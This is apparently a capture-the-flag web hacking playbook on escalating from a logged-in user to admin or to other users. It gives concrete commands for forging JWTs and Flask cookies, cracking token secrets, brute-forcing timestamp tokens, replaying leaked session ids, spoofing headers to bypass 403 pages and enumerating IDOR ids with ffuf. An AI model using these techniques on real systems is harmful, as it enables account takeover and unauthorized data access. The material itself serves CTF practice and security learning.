# Path: become someone else (admin, another user, more data)

Use when: you are logged in (or have a cookie/token), and the flag is behind "admin only", a 403,
another user's object, or a role. Not in yet → [auth-login](auth-login.md).

## 1. What carries your identity? (decode before you touch)
```bash
curl -si -c cj -b cj $T/login -d 'user=..&pass=..' | grep -i set-cookie
```
Also look at: URL params, hidden form fields, `Authorization:` header, localStorage (F12 → Application).

| Your token looks like | It is | Go |
|---|---|---|
| `role=user`, `admin=0`, `isAdmin=false`, `user=bob`, hidden `<input name=role>` | plain client-side value | change it (keep the real session cookie) → [client-side-trust](../03-auth/client-side-trust.md) (auth4) |
| base64 that decodes to `{"role":"user"}` / `user:bob` | encoded, not signed | decode, edit, re-encode |
| `eyJ…`.`eyJ…`.`sig` (3 parts) | **JWT** | §1a |
| Flask `session=eyJ…`.`XXXX`.`sig` / `.eJw…` | signed Flask cookie | `flask-unsign --decode -c '<cookie>'` → flag inside? Else crack `--unsign --wordlist wordlists/secrets/flask-secret-keys.txt` → `--sign` with `role: admin` ([flask-unsign](../tools/flask-unsign.md)) |
| Express `s%3A…` | signed connect.sid | need the secret (from a leak) → [client-side-trust](../03-auth/client-side-trust.md#signed-framework-cookies) |
| 32/40/64 hex, changes per login | maybe `md5(user)` / `sha1(user:time)` | `python scripts/auth/token_recipe.py <tok> --user <you> --ts-window 60` → recipe found → compute admin's. Recipe has a timestamp → trigger the admin login yourself ("refresh on-call", "rotate") and try every second around it: `ts_token_brute.py $T --trigger /bot/refresh-oncall --check /ticket/admin --cookie-name token --fmt 'sha1:admin:{ts}'` (auth9). Standard tools: `hashcat -m 100 -a 3 tok.txt '<you>:?d?d?d?d?d?d?d?d?d?d'` finds the recipe; `sha1sum` in a `seq` loop + `ffuf -b 'token=FUZZ'` tries the seconds → [predictable-tokens](../03-auth/predictable-tokens.md) |
| `gASV…`, `rO0AB…`, `O:4:"User"` | serialized object | [deserialization](deserialization.md) |
| random, long | real session | §2 (steal one) or §3–§5 |

### 1a. JWT (in this order)
```bash
python scripts/auth/jwt_tool_lite.py decode <jwt>
python jwt_tool.py <jwt>                          # standard tool (or jwt.io / CyberChef "JWT Decode")
```
| Step | You see | Go |
|---|---|---|
| decode | `flag{` in the payload | done (leak6) |
| `none <jwt> --set role=admin` | accepted | done (auth7). Rejected → try `--variant None` / `--no-dot` |
| `crack <jwt> --digits 4` then `-w wordlists/secrets/jwt-secrets.txt` | secret found | `sign <jwt> --secret <s> --set role=admin` (auth8) |
| secret not cracked | `kid`/`jku` header, RS256 public key exposed | [jwt §4](../03-auth/jwt.md#4-other-classic-flaws) |

## 2. Session ids that leak
| Where | Do |
|---|---|
| a public page has URLs with `sid=`/`token=` | open it → you are that user (auth3) → [token-in-url](../03-auth/token-in-url.md) |
| `/diagnostics`, `/debug`, logs list session ids | replay each: `python scripts/auth/session_swap.py $T --source /diagnostics --regex '[0-9a-f]{32}' --cookie sid --check /dashboard` (auth14). curl only: `for s in $(curl -s $T/diagnostics \| grep -oE '[0-9a-f]{32}'); do curl -s -b "sid=$s" $T/dashboard \| grep -o 'flag{[^}]*}'; done` |
| logout, then reuse the old cookie → still in | sessions never expire → any leaked old sid works → [session-hijack](../03-auth/session-hijack.md) |
| a bot/admin reads something you write | steal its cookie → [xss](xss.md) |

## 3. A page answers 403 / "staff only" / "come from X"
| Try | Works → |
|---|---|
| `-H "Referer: $T/<the page it names>"` | auth2 → [trusted-headers](../03-auth/trusted-headers.md) |
| `-H 'X-Forwarded-For: 127.0.0.1'` (also `X-Real-IP`, `Forwarded: for=127.0.0.1`) | IP allow-list bypass |
| `-H 'User-Agent: <the one it wants>'` | UA gate |
| `python scripts/recon/bypass_403.py $T/admin -c 'session=…'`, or `ffuf -u $T/admin -X FUZZ -w wordlists/fuzz/http-methods.txt -mc all -b 'session=…'` | path/method mismatch → [forced-browsing](../04-access-control/forced-browsing.md) |
| just request `/admin`, `/manager`, `/api/admin/*` from the JS with your cookie | link hidden, page not protected |

## 4. Objects by id (IDOR)
Your object is `/note/5`, `?id=5`, `/api/users/5`, `{"id":5}`.
| Try | You see | Go |
|---|---|---|
| ids `1`, `0`, `4`, `6` | someone else's object | enumerate: `python scripts/leak/idor_enum.py "$T/note/{}" --range 0-100 -c 'session=…'`, or `seq 0 100 > ids.txt; ffuf -u $T/note/FUZZ -w ids.txt -b 'session=…' -mc 200` (notes1) |
| same, plus `?verbose=true`, `?debug=1`, `?fields=*`, `.json` | extra fields (password, flag, notice) | leak5 → [idor](../04-access-control/idor.md) |
| other ids | 403 / 404 | try the **API** route, another verb (`PUT`/`DELETE`), id in body vs URL, `id[]=1`, UUIDs from other pages |
| `id=2-1` | same as `id=1` | it's also SQL → [sqli](sqli.md) |
| GraphQL `user(id:1)` | other users | [graphql](../05-injection/graphql.md) (`--aliases` to batch ids) |

## 5. Fields you are not supposed to send
Profile update / register / checkout JSON: add `"role":"admin"`, `"isAdmin":true`, `"owner_id":1`,
`"balance":99999`, `"verified":true`.
| You see | Go |
|---|---|
| response/profile now shows the new value | mass assignment → [mass-assignment](../04-access-control/mass-assignment.md) |
| ignored | look for hidden param names in JS → [parameter-discovery](../01-recon/parameter-discovery.md) |

## 6. Business logic
Money, quantities, loans, coupons, multi-step flows: the server trusts the **order** or **range** of values.
| Try | Go |
|---|---|
| negative / zero / huge / decimal amounts, `qty=-1` | [business-logic](../04-access-control/business-logic.md) |
| skip a step (call the final step URL directly), replay a step, reuse a one-time coupon | same note |
| send 20 identical requests at once (race) | same note |

## 7. Role pages still empty?
The flag is behind a **specific** role (director, approver, admin) or a feature only that role sees.
List the roles (SQL dump, JS, API responses, a "users" page) → become that exact role (cookie value,
forged JWT claim, forged SQL row in [auth-bypass](../06-sqli/auth-bypass.md)) → open **every** menu item.
Then → [next.md](next.md).
